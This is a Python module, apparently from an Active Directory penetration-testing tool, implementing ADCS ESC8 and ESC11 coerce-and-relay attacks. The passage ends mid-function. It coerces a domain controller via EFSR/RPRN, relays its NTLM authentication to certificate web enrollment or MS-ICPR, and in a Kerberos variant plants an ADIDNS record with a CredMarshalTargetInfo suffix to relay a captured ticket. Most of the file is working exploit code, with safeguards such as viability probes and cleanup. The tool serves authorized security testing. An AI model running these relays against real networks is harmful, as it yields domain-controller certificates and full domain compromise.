"""Native ADCS coerce-and-relay exploitation flows."""

from __future__ import annotations

import asyncio
import os
from dataclasses import dataclass
from pathlib import Path
from typing import Any

from aiosmb.commons.connection.factory import SMBConnectionFactory

from adscan_core.async_bridge import cancel_and_settle
from adscan_core.rich_output import print_info_debug
from adscan_internal.rich_output import mark_sensitive, print_info
from adscan_internal.services.adcs.esc_cleanup import (
    issued_certificate_cleanup_line,
    register_issued_certificate,
    plan_relay_dns_record,
    settle_relay_dns_record,
)
from adscan_internal.services.adcs.esc_types import EscConfig, EscResult
from adscan_internal.services.listener_ip import (
    ListenerIpSelection,
    report_callback_outcome,
    resolve_listener_ip,
)
from adscan_internal.services.adcs_web_enrollment_probe import (
    ADCSWebEnrollmentProbe,
    WebEnrollmentProbeResult,
)
from adscan_internal.services.adidns import ADIDNSConfig, adidns_a_record_scope
from adscan_internal.services.coercion.runner import NativeCoercionRunConfig
from adscan_internal.services.relay import (
    AdcsEsc8RelayConfig,
    AdcsEsc8RelayTarget,
    AdcsEsc11RelayConfig,
    AdcsEsc11RelayTarget,
    NativeCoerceRelayConfig,
    NativeRelayRunConfig,
    run_native_coerce_and_relay,
)
from adscan_internal.services.relay.adcs_esc8_krb import AdcsEsc8KrbRelayTarget
from adscan_internal.services.relay.display import (
    print_relay_cert_result,
    print_relay_no_auth,
    print_relay_not_viable,
    print_relay_preflight,
)
from adscan_internal.services.relay.smb_krb_capture import SMBKrbCaptureConfig, SMBKrbCaptureListener

_COERCION_PROTOCOLS = ("EFSR", "RPRN")
_RELAY_SOURCE = "smb"
_RELAY_PORT = 445
_HTTP_PORT = 80
_HTTPS_PORT = 443
_SMB_PORT = 445

# James Forshaw CredMarshalTargetInfo suffix — causes Windows Kerberos SPN canonicalization
# to request a ticket for cifs/<ca_hostname>.<domain> (existing SPN on the CA machine account)
# even though the DNS alias starts with a different name. This is the key to Kerberos relay
# without needing a computer account or SPN write.
# Reference: mayfly277 blog / krbrelayx GOAD ESC8 walkthrough
_CRED_MARSHAL_SUFFIX = "1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA"

#: Operator override for the ESC8 relay transport. ``auto`` / unset = posture-driven
#: (the default); ``ntlm`` / ``kerberos`` force a transport for a run.
ESC8_RELAY_TRANSPORT_ENV = "ADSCAN_ESC8_RELAY_TRANSPORT"


def resolve_esc8_relay_use_kerberos(domains_data: Any, *, domain: str) -> bool:
    """Choose the ESC8 relay transport: Kerberos when NTLM is disabled, else NTLM.

    Posture-driven through the existing NTLM accessor (``auth_posture_service.
    get_ntlm_status``), never a new probe or a local retry: a domain whose detected
    posture says NTLM is ``likely_disabled`` relays the coerced authentication over
    Kerberos (the DNS-prefix / opaque-blob relay); ``likely_enabled`` and UNKNOWN
    keep the classic NTLM default, so ADscan never forces Kerberos on a guess and the
    reactive posture system learns NTLM-disabled on the first real signal.

    An operator can override per run with ``ADSCAN_ESC8_RELAY_TRANSPORT=ntlm|kerberos``
    (``auto`` / unset = posture). Kerberos relay applies to ESC8 only — ESC11 (MS-ICPR
    over RPC) has no Kerberos relay variant.
    """
    override = str(os.environ.get(ESC8_RELAY_TRANSPORT_ENV, "")).strip().lower()
    if override in {"kerberos", "krb"}:
        return True
    if override == "ntlm":
        return False
    from adscan_internal.services.auth_posture_service import get_ntlm_status

    return get_ntlm_status(domains_data, domain=domain) == "likely_disabled"


#: Strong, unambiguous markers that a relayed NTLM authentication was refused
#: because NTLM is disabled (SSP collapse), NOT a target-side or credential
#: error. Deliberately NARROWER than ``smb_transport._NTLM_BLOCKED_MARKERS``:
#: it omits ``STATUS_LOGON_FAILURE`` (a wrong-credential answer, which for a
#: relay would be a target-side refusal) and bare ``NTLMSSP`` (too generic), so
#: the reactive Kerberos fallback never fires on an unrelated failure.
_ESC8_NTLM_BLOCKED_MARKERS = (
    "STATUS_NTLM_BLOCKED",
    "NTLM_BLOCKED",
    "SEC_E_UNSUPPORTED_FUNCTION",
    "0X80090302",
    "STATUS_NOT_SUPPORTED",
)


def esc8_ntlm_relay_blocked(result: EscResult) -> bool:
    """Whether an ESC8 NTLM relay failed specifically because NTLM is disabled.

    Conservative by design (Exposure-Validation): returns ``True`` only when the
    relay's recorded error text carries a strong NTLM-disabled marker. A
    target-side refusal (the CA denied the template, the request was refused), a
    coercion that never called back, or a listener problem is NOT NTLM-blocked and
    must never trigger the Kerberos fallback.
    """
    if result is None or result.success:
        return False
    texts: list[str] = [str(result.error or "")]
    ev = getattr(result, "evidence", None)
    if isinstance(ev, dict):
        relay_errors = ev.get("relay_errors")
        if isinstance(relay_errors, (list, tuple)):
            texts.extend(str(item) for item in relay_errors if item)
    haystack = " ".join(texts).upper()
    return any(marker in haystack for marker in _ESC8_NTLM_BLOCKED_MARKERS)


def _emit_esc8_ntlm_blocked_posture(config: EscConfig) -> None:
    """Teach the domain that NTLM is disabled, from an ESC8 relay observation.

    Routes the signal through the SAME posture sink the transports use
    (``make_workspace_posture_sink`` over the shell's ``domains_data``), so a
    later step reads ``NTLM_AUTHENTICATION=DISABLED`` instead of re-discovering
    it. Best-effort: never raises, and a missing shell is a silent no-op.
    """
    shell = getattr(config, "shell", None)
    domains_data = getattr(shell, "domains_data", None)
    if not isinstance(domains_data, dict):
        return
    try:
        from datetime import datetime, timezone

        from adscan_internal.services.domain_posture import (
            ConstraintCategory,
            PostureSignal,
            SignalConfidence,
            TriState,
        )
        from adscan_internal.services.posture_sink import make_workspace_posture_sink

        sink = make_workspace_posture_sink(domains_data)
        sink(
            PostureSignal(
                domain=str(config.domain or ""),
                category=ConstraintCategory.NTLM_AUTHENTICATION,
                state=TriState.DISABLED,
                confidence=SignalConfidence.HIGH,
                source="adcs_esc8_relay",
                signal_code="NTLM_REJECTED_VIA_ESC8_RELAY",
                message=(
                    "ESC8 relay saw the coerced NTLM authentication refused as "
                    "disabled by policy; retrying over Kerberos"
                ),
                protocol="http",
                observed_at=datetime.now(timezone.utc),
            )
        )
    except Exception as exc:  # noqa: BLE001 — posture telemetry must not break the step.
        from adscan_core import telemetry
        from adscan_core.rich_output import print_exception

        telemetry.capture_exception(exc)
        print_exception(exception=exc)


def _esc8_attempt_record(transport: str, result: EscResult) -> dict[str, Any]:
    """One entry of the per-step ESC8 relay-attempt log (transport + outcome)."""
    return {
        "transport": transport,
        "status": "success" if result.success else "failed",
        "reason": str(result.error or "") if not result.success else "",
    }


async def run_esc8_native(config: EscConfig) -> EscResult:
    """Run ESC8 with posture-driven transport and a reactive Kerberos fallback.

    * ``use_kerberos=True`` (posture already chose Kerberos) → the Kerberos
      variant directly.
    * Otherwise the NTLM relay first. If it succeeds, or fails for any reason
      other than NTLM being disabled, that result stands.
    * If the NTLM relay fails BECAUSE NTLM is disabled (``esc8_ntlm_relay_blocked``)
      AND the policy allows the Kerberos variant
      (``config.esc8_allow_kerberos_fallback``), the domain learns NTLM is
      disabled (posture sink) and the step retries ONCE over Kerberos, under the
      same step. Both attempts are recorded on the result
      (``evidence['esc8_relay_attempts']``).
    * If NTLM is disabled but the policy refuses the Kerberos variant, the NTLM
      result stands as an honest "attempted" and carries why the fallback did
      not run.
    """
    if config.use_kerberos:
        result = await run_esc8_krb(config)
        result.evidence["esc8_relay_attempts"] = [_esc8_attempt_record("kerberos", result)]
        return result

    ntlm_result = await run_esc8(config)
    attempts = [_esc8_attempt_record("ntlm", ntlm_result)]
    if ntlm_result.success or not esc8_ntlm_relay_blocked(ntlm_result):
        ntlm_result.evidence["esc8_relay_attempts"] = attempts
        return ntlm_result

    # NTLM is disabled on the target. Teach the domain either way.
    _emit_esc8_ntlm_blocked_posture(config)
    if not config.esc8_allow_kerberos_fallback:
        ntlm_result.evidence["esc8_relay_attempts"] = attempts
        ntlm_result.evidence["esc8_kerberos_fallback"] = "refused_by_policy"
        ntlm_result.error = (
            "NTLM is disabled on the target and the scan policy refuses the ESC8 "
            "Kerberos relay variant (it writes a DNS record), so the relay could "
            "not proceed."
        )
        return ntlm_result

    print_info(
        "ESC8: the NTLM relay was refused because NTLM is disabled; "
        "retrying over Kerberos."
    )
    krb_result = await run_esc8_krb(config)
    attempts.append(_esc8_attempt_record("kerberos", krb_result))
    krb_result.evidence["esc8_relay_attempts"] = attempts
    return krb_result


# Honest, client-safe abort reasons for a non-viable ESC8 avenue. These are the
# EXISTENCE-condition case (no ESC8 vulnerability at all), NOT a closed avenue of
# a still-existing weakness — so they are surfaced as a neutral "not viable"
# outcome, never as ``closed_by_configuration`` (see CLAUDE.md § "Status
# vocabularies" → orthogonal-avenue vs existence-condition).
_ESC8_NOT_LISTENING_REASON = (
    "ADCS web enrollment is not listening on the CA — ESC8 is not viable; "
    "no certificate is obtainable from this host."
)
_ESC8_EPA_REASON = (
    "ADCS web enrollment is reachable only over HTTPS with Extended Protection "
    "for Authentication (channel binding) enforced — the relayed authentication "
    "is rejected, so ESC8 is not viable against this host."
)


@dataclass
class _Esc8SchemeDecision:
    """Result of the ESC8 relay pre-flight probe.

    Either a viable relay transport (``scheme`` + ``port``), or an
    ``abort_reason`` when the probe PROVED the CA web-enrollment avenue cannot
    yield a certificate. In the abort case the caller skips the coercion
    entirely — firing an OPSEC-costly, EDR-visible coercion against an endpoint
    that can never complete the relay is false effort, and the surviving
    "listener timed out" message would misdiagnose the cause.
    """

    scheme: str | None = None
    port: int | None = None
    abort_reason: str | None = None
    # Observed web-enrollment transport surface (from the EPA-aware probe), so the
    # persisted ESC8 finding can carry the exact vector it relayed over and drive
    # a remediation conditional on scheme + EPA (see adcs_esc8_transport SSOT).
    http_available: bool | None = None
    https_available: bool | None = None
    epa_enforced: bool | None = None

    @property
    def viable(self) -> bool:
        return self.abort_reason is None


async def _resolve_esc8_scheme(config: EscConfig) -> _Esc8SchemeDecision:
    """Decide the certsrv scheme/port for the relay from a live HTTP-aware probe.

    The collector probe runs at collection time, not exploitation time, so its
    result is not reachable from this call site. We re-probe here — it is
    host-only (no credentials), fast, and HTTP-aware: it confirms the
    ``/certsrv/`` endpoint answers with a 401 + NTLM/Negotiate per scheme.

    The probe's own viability verdict is honored BEFORE any coercion:

    * Both TCP/80 and TCP/443 closed (certain, ADscan-observed) → the CA is not
      listening for web enrollment → ABORT: there is no ESC8 vulnerability here.
    * The sole avenue is HTTPS with EPA (channel binding) enforced, and HTTP is
      not available → the relay is defeated → ABORT.
    * A scheme answered with NTLM/Negotiate → relay to it HTTP-first (HTTP is
      EPA-agnostic and always relays; HTTPS is used only as the sole EPA-free
      avenue). See the selection block below.
    * Genuinely AMBIGUOUS (a port is OPEN but NTLM/Negotiate could not be
      confirmed, or the probe itself errored) → default to HTTP rather than
      aborting a chain the operator launched.
    """
    probe_host = config.ca_fqdn or config.ca_host
    if not probe_host:
        # No host to probe — cannot prove non-viability. Preserve the legacy
        # "default to http" behaviour for this ambiguous case.
        return _Esc8SchemeDecision(scheme="http", port=_HTTP_PORT)

    try:
        result: WebEnrollmentProbeResult = await ADCSWebEnrollmentProbe().probe(
            host=probe_host
        )
    except Exception:  # noqa: BLE001 — probe is best-effort; ambiguous → default http
        return _Esc8SchemeDecision(scheme="http", port=_HTTP_PORT)

    masked = mark_sensitive(probe_host, "host")

    # CERTAIN non-viability: BOTH web-enrollment ports ACTIVELY REFUSED the
    # connection — nothing is listening, so there is no certsrv endpoint to relay
    # to. Abort before the coercion. Crucially this keys on ``*_refused`` (a
    # ConnectionRefusedError), NOT on ``*_enabled`` (which is also False on a mere
    # TIMEOUT): a flaky/slow CA that times out is NOT a certain closure, and
    # treating it as one would false-abort a genuinely viable ESC8 whenever the
    # CA is momentarily unresponsive. A timeout falls through to the legacy
    # default-to-http below (attempt rather than false-abort).
    if result.https_refused and result.http_refused:
        print_info_debug(
            f"[esc8] web enrollment actively refused on 80+443 — aborting: host={masked}"
        )
        return _Esc8SchemeDecision(abort_reason=_ESC8_NOT_LISTENING_REASON)

    # CERTAIN non-viability: the only avenue is HTTPS and EPA is enforced. The
    # probe encodes this as web_enrollment_enabled=False with epa_enforced=True
    # while HTTP offers no NTLM avenue of its own.
    if (
        not result.web_enrollment_enabled
        and result.epa_enforced is True
        and result.https_ntlm
        and not result.http_ntlm
    ):
        print_info_debug(
            f"[esc8] only HTTPS avenue is EPA-enforced — aborting: host={masked}"
        )
        return _Esc8SchemeDecision(abort_reason=_ESC8_EPA_REASON)

    # ESC8 relay scheme — HTTP-first.
    #
    # An HTTP relay is EPA-agnostic and always succeeds when certsrv offers NTLM
    # over HTTP: there is no TLS channel, so there is no channel binding to
    # defeat, and it avoids the TLS-teardown complexity of the HTTPS path. HTTPS
    # relays ONLY when the CA does not enforce EPA, so it is used solely when HTTP
    # is not an NTLM avenue. The two certain non-viable cases (nothing listening,
    # and HTTPS-only-with-EPA) were already aborted above, so if HTTPS is the only
    # remaining avenue here it is EPA-free. This mirrors the certipy / ntlmrelayx
    # default of relaying to http://<ca>/certsrv/, and prefers the transport where
    # a hardened HTTPS endpoint (EPA) cannot silently defeat the relay while a
    # working HTTP avenue exists.
    if result.http_ntlm:
        print_info_debug(
            f"[esc8] relay scheme=http (HTTP-first: EPA-agnostic NTLM avenue): host={masked}"
        )
        return _Esc8SchemeDecision(
            scheme="http",
            port=_HTTP_PORT,
            http_available=result.http_ntlm,
            https_available=result.https_ntlm,
            epa_enforced=result.epa_enforced,
        )
    if result.https_ntlm:
        print_info_debug(
            f"[esc8] relay scheme=https (sole NTLM avenue; EPA-free): host={masked}"
        )
        return _Esc8SchemeDecision(
            scheme="https",
            port=_HTTPS_PORT,
            http_available=result.http_ntlm,
            https_available=result.https_ntlm,
            epa_enforced=result.epa_enforced,
        )

    # A port is open but NTLM/Negotiate could not be confirmed — genuinely
    # ambiguous. Keep the legacy default rather than aborting.
    print_info_debug(
        f"[esc8] probe did not confirm an NTLM/Negotiate certsrv endpoint; "
        f"defaulting relay to http: host={masked}"
    )
    return _Esc8SchemeDecision(scheme="http", port=_HTTP_PORT)


def _stamp_esc8_transport(
    result: EscResult, decision: _Esc8SchemeDecision, *, relay_auth: str
) -> EscResult:
    """Record the observed ESC8 transport + EPA + relay auth on the result (SSOT).

    Stamped at this ONE seam so the persisted ESC8 finding — and the report /
    web CTEM remediation derived from it — carries the exact vector the relay
    used (the certsrv scheme, the observed channel-binding state, and WHICH
    authentication protocol the coerced authentication was relayed over), never a
    generic guess. Best effort: never mutate a caller-supplied evidence identity
    into something the downstream reader cannot parse.
    """

    from adscan_core.reporting.adcs_esc8_transport import (
        ESC8_TRANSPORT_KEY,
        build_esc8_transport,
    )

    if not isinstance(result.evidence, dict):
        result.evidence = {}
    result.evidence[ESC8_TRANSPORT_KEY] = build_esc8_transport(
        observed_scheme=decision.scheme or "",
        http_available=decision.http_available,
        https_available=decision.https_available,
        epa_enforced=decision.epa_enforced,
        relay_auth=relay_auth,
    )
    return result


def _esc8_not_viable_result(technique: str, reason: str) -> EscResult:
    """Build the honest, neutral EscResult for an aborted-before-coercion ESC8.

    No coercion ran and nothing was changed on the domain, so ``rollback_ok``
    stays True. ``not_viable`` marks this as an existence-condition non-outcome
    (there is no ESC8 vulnerability), distinct from an ``attempted`` step that
    ran and failed.
    """
    print_relay_not_viable(technique=technique, reason=reason)
    return EscResult(
        success=False,
        esc=8,
        error=reason,
        evidence={"not_viable": True, "coercion_attempted": False},
    )


async def _declined_before_coercion(config: EscConfig, technique: str) -> EscResult | None:
    """Reversible by construction (§ 5.1): no coercion for a certificate nobody can revoke.

    The relay obtains its certificate outside the enrollment seam, so the revoke
    right on this CA is established here, before a domain controller is made to
    authenticate to the scanner.
    """
    from adscan_internal.services.adcs.reversal_capability import (  # noqa: PLC0415
        esc_reversal_refusal,
    )

    return await esc_reversal_refusal(config, technique=technique, surface="esc_relay")


async def run_esc8(config: EscConfig) -> EscResult:
    """Run native ESC8: coerce a DC and relay NTLM to ADCS Web Enrollment."""

    declined = await _declined_before_coercion(config, "ADCSESC8")
    if declined is not None:
        return declined
    listener = _listener_host(config)
    if not listener.ip:
        return _listener_unresolved_result("ESC8: ADCS Web Enrollment", 8, listener)
    listener_host = listener.ip
    output_dir = Path(config.workspace_dir or ".") / "adcs" / "esc8"
    template = config.template or "DomainController"

    decision = await _resolve_esc8_scheme(config)
    if not decision.viable:
        return _esc8_not_viable_result("ESC8 — ADCS Web Enrollment", decision.abort_reason)
    scheme, port = decision.scheme, decision.port

    print_relay_preflight(
        technique=f"ESC8: ADCS Web Enrollment ({scheme.upper()})",
        coerce_target=config.dc_ip,
        ca_host=config.ca_host,
        ca_name=config.ca_name or "ADCS-CA",
        template=template,
        listener_host=listener_host,
        listener_port=_RELAY_PORT,
        source=_RELAY_SOURCE,
        protocols=_COERCION_PROTOCOLS,
    )

    target = AdcsEsc8RelayTarget(
        AdcsEsc8RelayConfig(
            ca_host=config.ca_host,
            ca_fqdn=config.ca_fqdn,
            template=template,
            output_dir=output_dir,
            scheme=scheme,
            port=port,
        )
    )
    result = await _run_adcs_relay_chain(config, listener_host, target)
    esc_result = _relay_chain_to_esc_result(
        result, config=config, esc=8,
        technique="ESC8",
        fallback_error="ESC8 relay did not issue a certificate",
    )
    return _stamp_esc8_transport(esc_result, decision, relay_auth="ntlm")


async def run_esc11(config: EscConfig) -> EscResult:
    """Run native ESC11: coerce a DC and relay NTLM to MS-ICPR."""

    declined = await _declined_before_coercion(config, "ADCSESC11")
    if declined is not None:
        return declined
    listener = _listener_host(config)
    if not listener.ip:
        return _listener_unresolved_result("ESC11: MS-ICPR (RPC/DCOM)", 11, listener)
    listener_host = listener.ip
    output_dir = Path(config.workspace_dir or ".") / "adcs" / "esc11"
    template = config.template or "DomainController"

    print_relay_preflight(
        technique="ESC11: MS-ICPR (RPC/DCOM)",
        coerce_target=config.dc_ip,
        ca_host=config.ca_host,
        ca_name=config.ca_name or "ADCS-CA",
        template=template,
        listener_host=listener_host,
        listener_port=_RELAY_PORT,
        source=_RELAY_SOURCE,
        protocols=_COERCION_PROTOCOLS,
    )

    target = AdcsEsc11RelayTarget(
        AdcsEsc11RelayConfig(
            ca_host=config.ca_host,
            ca_name=config.ca_name,
            template=template,
            output_dir=output_dir,
            domain=config.domain,
            dc_ip=config.dc_ip,
            ca_fqdn=config.ca_fqdn,
        )
    )
    result = await _run_adcs_relay_chain(config, listener_host, target)
    return _relay_chain_to_esc_result(
        result, config=config, esc=11,
        technique="ESC11",
        fallback_error="ESC11 relay did not issue a certificate",
    )


async def _run_adcs_relay_chain(config: EscConfig, listener_host: str, target):
    """Shared native coerce + SMB relay chain for ADCS relay ESCs."""

    # When Kerberos is requested, aiosmb derives ``cifs/<target>`` from the
    # first arg. Pass the DC FQDN so the SPN matches the registration; fall
    # back to the IP only for NTLM (where SPN is irrelevant).
    smb_target = (
        config.dc_fqdn if (config.use_kerberos and config.dc_fqdn) else config.dc_ip
    )
    factory = SMBConnectionFactory.from_components(
        smb_target,
        config.username,
        config.effective_secret or "",
        secrettype=_secret_type(config.effective_secret or ""),
        domain=config.auth_domain or config.domain,
        dcip=config.auth_kdc or config.dc_ip,
        authproto="kerberos" if config.use_kerberos else "ntlm",
    )

    return await run_native_coerce_and_relay(
        targets=[target],
        coercion_connection_factory=factory,
        coercion_target_host=config.dc_ip,
        coercion_target_name=config.dc_ip,
        config=NativeCoerceRelayConfig(
            shell=config.shell,
            listener_host=listener_host,
            relay=NativeRelayRunConfig(
                source=_RELAY_SOURCE,
                listen_host="0.0.0.0",
                listen_port=_RELAY_PORT,
                max_authentications=1,
                timeout_seconds=120,
                stop_on_first_success=True,
            ),
            coercion=NativeCoercionRunConfig(
                listener_host=listener_host,
                listener_auth_type="smb",
                timeout_seconds=60,
                protocols=_COERCION_PROTOCOLS,
                transports=("ncan_np",),
                show_summary=False,
            ),
        ),
    )


async def run_esc8_krb(config: EscConfig) -> EscResult:
    """ESC8 Kerberos relay — DNS prefix trick + SMB capture → opaque forward to certsrv.

    Flow (matches mayfly277 blog / krbrelayx approach):
      1. Derive relay alias from CA hostname: <ca_hostname><random>.<domain>
         e.g. kingslanding7f3a.sevenkingdoms.local
         This prefix causes Windows to resolve the Kerberos SPN using the CA machine account
         (cifs/kingslanding.sevenkingdoms.local on KINGSLANDING$) — no SPN write needed.
      2. Add ADIDNS A record: relay_alias → listener_host
      3. Start SMB listener on port 445
      4. Coerce DC via EFSR/RPRN → DC authenticates to relay alias via SMB Kerberos
         (ticket encrypted with KINGSLANDING$'s key because SPN maps to the CA machine)
      5. Capture the raw SPNEGO blob from SMB SESSION_SETUP
      6. Forward the blob opaquely to certsrv via HTTP — IIS on the CA decrypts with its
         own machine key → certificate issued as the coerced DC machine account
      7. Cleanup: delete DNS record (RAII)

    No computer account creation, no SPN write — DNS-only setup.
    """
    declined = await _declined_before_coercion(config, "ADCSESC8")
    if declined is not None:
        return declined
    listener = _listener_host(config)
    if not listener.ip:
        return _listener_unresolved_result("ESC8: Kerberos relay", 8, listener)
    listener_host = listener.ip
    output_dir = Path(config.workspace_dir or ".") / "adcs" / "esc8_krb"
    template = config.template or "DomainController"

    # Honor the probe's viability verdict BEFORE creating the ADIDNS record or
    # coercing — both are OPSEC-costly and pointless if the CA cannot answer.
    decision = await _resolve_esc8_scheme(config)
    if not decision.viable:
        return _esc8_not_viable_result(
            "ESC8 — Kerberos relay", decision.abort_reason
        )
    scheme, port = decision.scheme, decision.port

    # Relay alias: <ca_short_hostname><CredMarshalTargetInfo suffix>
    # The fixed suffix causes Windows Kerberos to canonicalize the SPN to
    # cifs/<ca_hostname>.<domain> (existing SPN on the CA machine account).
    # This is the James Forshaw / mayfly277 DNS prefix trick.
    ca_short = _ca_short_hostname(config)
    relay_name = config.relay_hostname or f"{ca_short}{_CRED_MARSHAL_SUFFIX}"
    relay_fqdn = f"{relay_name}.{config.domain}"

    print_relay_preflight(
        technique="ESC8: Kerberos relay (DNS prefix trick, opaque forward)",
        coerce_target=config.dc_ip,
        ca_host=config.ca_host,
        ca_name=config.ca_name or "ADCS-CA",
        template=template,
        listener_host=listener_host,
        listener_port=_SMB_PORT,
        source="smb-krb",
        protocols=_COERCION_PROTOCOLS,
    )
    print_info(
        f"Relay alias: [cyan]{mark_sensitive(relay_fqdn, 'hostname')}[/] → "
        f"{mark_sensitive(listener_host, 'ip')}  "
        f"(prefix matches CA hostname → reuses existing SPN)"
    )

    dns_cfg = ADIDNSConfig(
        dc_ip=config.dc_ip,
        domain=config.domain,
        username=config.username,
        password=config.effective_secret or "",
        # Split-DC/DNS (issue #15): EscConfig already resolves the AD-zone DNS
        # server from the shell; forward it for the SOA-serial query. Absent -> DC.
        dns_server=config.dns_server,
    )

    krb_target = AdcsEsc8KrbRelayTarget(
        AdcsEsc8RelayConfig(
            ca_host=config.ca_host,
            ca_fqdn=config.ca_fqdn,
            template=template,
            output_dir=output_dir,
            scheme=scheme,
            port=port,
        )
    )

    # The Kerberos relay writes an ADIDNS A record (the DNS-prefix alias). Unlike
    # the NTLM path (which writes no DNS record), this is a durable directory
    # mutation, so it goes through the write-ahead protocol: recorded BEFORE the
    # write, confirmed once the record exists, and settled by the RAII scope's
    # revert from a confirming re-read. A session killed mid-capture leaves the
    # record for the next session to resolve. See esc_cleanup.
    from adscan_internal.services.write_intent import (  # noqa: PLC0415
        WriteIntentNotPersisted,
    )

    try:
        dns_intent = plan_relay_dns_record(
            config.shell,
            domain=config.domain,
            technique="ADCSESC8: Kerberos relay DNS alias",
            fqdn=relay_fqdn,
            zone=config.domain,
            exec_username=config.username,
            exec_password=config.effective_secret or "",
        )
    except WriteIntentNotPersisted as exc:
        return EscResult(
            success=False,
            esc=8,
            error=(
                "ESC8 Kerberos relay not run: the DNS record it needs could not be "
                f"recorded before the write ({exc})"
            ),
            evidence={"coercion_attempted": False},
        )

    def _settle_relay_dns(confirmed: bool, record) -> None:
        settle_relay_dns_record(
            config.shell,
            dns_intent.change_id,
            deleted=confirmed,
            fqdn=getattr(record, "fqdn", relay_fqdn),
            node_dn=getattr(record, "node_dn", ""),
            reverter=config.username or "",
        )

    record_added = False
    try:
        async with adidns_a_record_scope(
            dns_cfg, relay_name, listener_host, on_revert=_settle_relay_dns
        ):
            record_added = True
            dns_intent.applied()
            await asyncio.sleep(60)  # Windows DNS needs ~60s to propagate ADIDNS records from LDAP
            result = await _run_adcs_smb_krb_relay_chain(
                config, listener_host, relay_name, relay_fqdn, krb_target
            )
    except RuntimeError:
        # The directory refused the record (``adidns_add_a_record`` raises
        # RuntimeError for a refused add): nothing was written.
        if not record_added:
            dns_intent.not_applied()
        raise
    except BaseException:
        # Any other failure before the record was confirmed may have landed it:
        # the record stays an intent for the next session to resolve.
        if not record_added:
            dns_intent.mark_outcome_unknown()
        raise

    esc_result = _relay_result_to_esc(
        result,
        config=config,
        esc=8,
        technique="ESC8-KRB",
        fallback_error="ESC8 Kerberos relay did not issue a certificate",
    )
    return _stamp_esc8_transport(esc_result, decision, relay_auth="kerberos")


async def _run_adcs_smb_krb_relay_chain(
    config: EscConfig,
    listener_host: str,
    coerce_listener_name: str,
    relay_fqdn: str,
    target: AdcsEsc8KrbRelayTarget,
) -> object:
    """Start SMB listener + coerce DC to authenticate via Kerberos SMB → opaque relay.

    coerce_listener_name is the short hostname (no domain) embedded in the UNC path sent
    to the victim during coercion. Windows Kerberos SPN canonicalization sees the
    CredMarshalTargetInfo suffix in the hostname and requests a ticket for the CA machine
    account SPN instead of constructing a new non-existent SPN.
    """
    capture_queue: asyncio.Queue[bytes] = asyncio.Queue()
    listener = SMBKrbCaptureListener(
        SMBKrbCaptureConfig(
            listen_host="0.0.0.0",
            listen_port=_SMB_PORT,
            timeout_seconds=120.0,
            # The coerced DC is the caller we want; the background capture keeps
            # every other caller on the shared port.
            expected_sources=tuple(
                host for host in (config.dc_ip, config.dc_fqdn) if host
            ),
        ),
        capture_queue,
    )

    # When Kerberos is requested, aiosmb derives ``cifs/<target>`` from the
    # first arg. Pass the DC FQDN so the SPN matches the registration; fall
    # back to the IP only for NTLM (where SPN is irrelevant).
    smb_target = (
        config.dc_fqdn if (config.use_kerberos and config.dc_fqdn) else config.dc_ip
    )
    factory = SMBConnectionFactory.from_components(
        smb_target,
        config.username,
        config.effective_secret or "",
        secrettype=_secret_type(config.effective_secret or ""),
        domain=config.auth_domain or config.domain,
        dcip=config.auth_kdc or config.dc_ip,
        authproto="kerberos" if config.use_kerberos else "ntlm",
    )

    return await _run_smb_krb_capture_and_relay(
        config,
        listener,
        capture_queue,
        factory,
        listener_host,
        coerce_listener_name,
        target,
    )


#: Bound on stopping the Kerberos-relay coercion once the capture is in (or
#: never came). Same rule as the NTLM chain (``relay.coerce``).
_KRB_COERCION_CANCEL_BUDGET_SECONDS = 8.0


async def _run_smb_krb_capture_and_relay(
    config: EscConfig,
    listener: SMBKrbCaptureListener,
    capture_queue: "asyncio.Queue[bytes]",
    factory,
    listener_host: str,
    coerce_listener_name: str,
    target: AdcsEsc8KrbRelayTarget,
) -> object:
    """Start the Kerberos capture listener, coerce, relay the captured blob."""
    from adscan_internal.services.relay.core import (
        RelayListenerUnavailableError,
        RelayRunResult,
        report_relay_listener_unavailable,
    )

    try:
        await listener.start()
    except RelayListenerUnavailableError as exc:
        # The SMB listen port could not be opened. Return a failed chain result
        # carrying the classified reason, without coercing the target.
        report_relay_listener_unavailable(exc, technique="ESC8 (Kerberos relay)")
        return _KrbRelayChainResult(
            relay_result=RelayRunResult(
                results=(),
                timed_out=False,
                authentications_seen=0,
                listener_error=exc.reason_summary,
            ),
            coercion_success=False,
            coercion_attempts=0,
        )

    coercion_task: "asyncio.Task[object] | None" = None
    try:
        coercion_task = asyncio.create_task(
            _coerce_smb_krb(config, factory, coerce_listener_name)
        )
        try:
            spnego_bytes = await asyncio.wait_for(capture_queue.get(), timeout=120.0)
        except asyncio.TimeoutError:
            _report_krb_callback(config, listener_host, arrived=False)
            return _KrbRelayChainResult(
                relay_result=RelayRunResult(results=(), timed_out=True, authentications_seen=0),
                coercion_success=False,
                coercion_attempts=0,
            )

        _report_krb_callback(config, listener_host, arrived=True)
        relay_result_item = await target.run(spnego_bytes)
    finally:
        # Stop the coercion within a bound on every exit. A bare ``cancel()``
        # left the task for the loop teardown, which waited on it with no bound.
        await cancel_and_settle(
            coercion_task, grace=_KRB_COERCION_CANCEL_BUDGET_SECONDS, label="coercion"
        )
        await listener.stop()

    return _KrbRelayChainResult(
        relay_result=RelayRunResult(
            results=(relay_result_item,),
            timed_out=False,
            authentications_seen=1,
        ),
        coercion_success=True,
        coercion_attempts=1,
    )


def _report_krb_callback(config: EscConfig, listener_host: str, *, arrived: bool) -> None:
    """Record/advise on the callback for the Kerberos relay's own listener."""

    try:
        report_callback_outcome(
            config.shell,
            advertised_ip=listener_host,
            target=config.dc_ip,
            arrived=arrived,
        )
    except Exception as exc:  # noqa: BLE001 - evidence must never fail the chain
        print_info_debug(f"callback outcome not recorded: {type(exc).__name__}")


async def _coerce_smb_krb(config: EscConfig, factory, coerce_listener_name: str) -> None:
    """Trigger coercion — DC authenticates via Kerberos to the relay alias hostname.

    coerce_listener_name must be the short hostname (no FQDN, no IP) so that Windows
    Kerberos applies SPN canonicalization. Using a FQDN or IP would bypass canonicalization
    and cause NTLM fallback instead of Kerberos.
    """
    from adscan_internal.services.coercion.runner import run_native_coercion

    # target_name must be the victim's DNS hostname (not IP) so the RPC bind uses the
    # correct DC identity. The listener embedded in the coercion UNC path is the relay alias.
    target_name = config.ca_fqdn or config.ca_host or config.dc_ip

    await run_native_coercion(
        connection_factory=factory,
        target_host=config.dc_ip,
        target_name=target_name,
        config=NativeCoercionRunConfig(
            listener_host=coerce_listener_name,
            listener_auth_type="smb",
            timeout_seconds=60,
            protocols=_COERCION_PROTOCOLS,
            transports=("ncan_np",),
            show_summary=False,
        ),
